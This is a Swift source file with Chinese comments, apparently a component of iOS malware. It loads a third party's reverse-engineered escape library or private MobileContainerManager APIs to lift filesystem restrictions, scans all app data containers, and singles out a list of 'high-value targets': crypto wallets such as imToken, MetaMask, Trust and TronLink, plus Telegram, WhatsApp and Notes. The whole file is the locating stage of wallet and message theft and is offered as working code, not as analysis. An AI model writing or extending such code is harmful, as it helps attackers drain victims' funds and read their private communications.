import Foundation

/// 容器枚举与访问
///
/// 逆向依据（libuiopsersvc 导出符号）：
///   MCMBridgeAvailable / MCMEnumerateIdentifiersForClass
///   MCMFilzaVirtualRoot / MCMFilzaDataContainerPath
///   MCMFilzaSetUnrestrictedFilesystem / MCMFilzaPathHasActiveLease
///   MCMFilzaIsRunningInLiveContainer / OBJC_CLASS_$_MCMLease
///
/// 两条路：
///   A. 调他们的 libuiopsersvc 导出（最稳，符号同名）
///   B. 直接 dlopen MobileContainerManager 私有 framework（可移植）
/// 这里两条都实现，优先 A，失败回退 B。
final class MCMBridge {
    static let shared = MCMBridge()

    private var svc: UnsafeMutableRawPointer?

    // MARK: - 他们的库

    private func loadService() -> UnsafeMutableRawPointer? {
        if let s = svc { return s }
        for p in ["@executable_path/Frameworks/libuiopsersvc.framework/libuiopsersvc",
                  "@executable_path/Frameworks/libAlbumEscape.dylib"] {
            if let h = dlopen(p, RTLD_NOW) {
                svc = h
                return h
            }
        }
        return nil
    }

    var bridgeAvailable: Bool {
        guard let h = loadService(), let f = dlsym(h, "MCMBridgeAvailable") else { return false }
        typealias Fn = @convention(c) () -> Int32
        return unsafeBitCast(f, to: Fn.self)() != 0
    }

    /// 把进程文件系统设为不受限（他们的做法，需先有内核原语）
    @discardableResult
    func setUnrestrictedFilesystem() -> Bool {
        guard let h = loadService(), let f = dlsym(h, "MCMFilzaSetUnrestrictedFilesystem") else { return false }
        typealias Fn = @convention(c) () -> Int32
        return unsafeBitCast(f, to: Fn.self)() == 0
    }

    /// 枚举某类容器的 identifier 列表
    /// class: 0=App 1=AppData 2=AppGroup 3=SystemData
    func enumerateIdentifiers(cls: Int32 = 1) -> [String] {
        guard let h = loadService(), let f = dlsym(h, "MCMEnumerateIdentifiersForClass") else { return [] }
        typealias Fn = @convention(c) (Int32) -> Unmanaged<CFArray>?
        guard let arr = unsafeBitCast(f, to: Fn.self)(cls)?.takeRetainedValue() as? [String] else { return [] }
        return arr
    }

    /// 由 bundle id 取 Data 容器路径（优先走他们的符号）
    func dataContainerPath(bundleID: String) -> String? {
        if let h = loadService(), let f = dlsym(h, "MCMFilzaDataContainerPath") {
            typealias Fn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutablePointer<CChar>?
            if let p = unsafeBitCast(f, to: Fn.self)(bundleID) {
                defer { free(p) }
                return String(cString: p)
            }
        }
        return fallbackContainerPath(bundleID: bundleID)
    }

    // MARK: - 回退：直接问 MCM 私有 framework

    private func mcmClass(_ name: String) -> AnyClass? {
        if let c = NSClassFromString(name) { return c }
        for fw in ["/System/Library/PrivateFrameworks/MobileContainerManager.framework/MobileContainerManager"] {
            dlopen(fw, RTLD_NOW)
        }
        return NSClassFromString(name)
    }

    func fallbackContainerPath(bundleID: String) -> String? {
        guard let cls = mcmClass("MCMAppDataContainer") as? NSObject.Type else { return nil }
        let sel = NSSelectorFromString("containerWithIdentifier:createIfNecessary:existed:error:")
        guard cls.responds(to: sel) else { return nil }
        typealias Fn = @convention(c) (AnyObject, Selector, NSString, Bool, UnsafeMutablePointer<ObjCBool>, UnsafeMutablePointer<NSError?>?) -> AnyObject?
        let imp = cls.method(for: sel)
        let fn = unsafeBitCast(imp, to: Fn.self)
        var existed: ObjCBool = false
        var err: NSError?
        guard let cont = fn(cls as AnyObject, sel, bundleID as NSString, false, &existed, &err) else {
            return nil
        }
        if let u = cont.value(forKey: "url") as? URL { return u.path }
        if let p = cont.value(forKey: "containerPath") as? String { return p }
        return nil
    }

    // MARK: - 扫描全部 App 容器

    /// 返回 [(bundle, path)]，按目录遍历兜底（已拿到 ext-table 权限时最可靠）
    func scanContainers() -> [(String, String)] {
        var out: [(String, String)] = []
        let root = "/private/var/mobile/Containers/Data/Application"
        guard let dirs = try? FileManager.default.contentsOfDirectory(atPath: root) else { return out }
        for uuid in dirs {
            let p = root + "/" + uuid
            guard let metas = try? FileManager.default.contentsOfDirectory(atPath: p) else { continue }
            var bundle = "?"
            if metas.contains(".com.apple.mobile_container_manager.metadata.plist") {
                let mp = p + "/.com.apple.mobile_container_manager.metadata.plist"
                if let d = try? Data(contentsOf: URL(fileURLWithPath: mp)),
                   let pl = try? PropertyListSerialization.propertyList(from: d, format: nil) as? [String: Any] {
                    bundle = (pl["MCMMetadataIdentifier"] as? String) ?? "?"
                }
            }
            out.append((bundle, p))
        }
        return out
    }

    /// 高价值目标
    static let targets: [(String, String)] = [
        ("im.token.app", "imToken"),
        ("com.global.wallet.ios", "TokenPocket"),
        ("vip.mytokenpocket", "TokenPocket(alt)"),
        ("pro.tokenpocket.tp", "TokenPocket(pro)"),
        ("com.bitpie.wallet", "Bitpie"),
        ("com.trustwallet.app", "Trust"),
        ("org.tonhub.wallet", "Tonhub"),
        ("com.tonkeeper.app", "Tonkeeper"),
        ("io.metamask.MetaMask", "MetaMask"),
        ("com.tronlink.hdwallet", "TronLink"),
        ("ph.telegra.Telegraph", "Telegram"),
        ("com.apple.mobilenotes", "Notes"),
        ("net.whatsapp.WhatsApp", "WhatsApp"),
    ]

    /// 只挑目标 App 的容器
    func targetContainers() -> [(String, String, String)] {
        let all = scanContainers()
        var out: [(String, String, String)] = []
        for (bundle, path) in all {
            for (key, label) in Self.targets where bundle.contains(key) {
                out.append((bundle, label, path))
            }
        }
        return out
    }
}
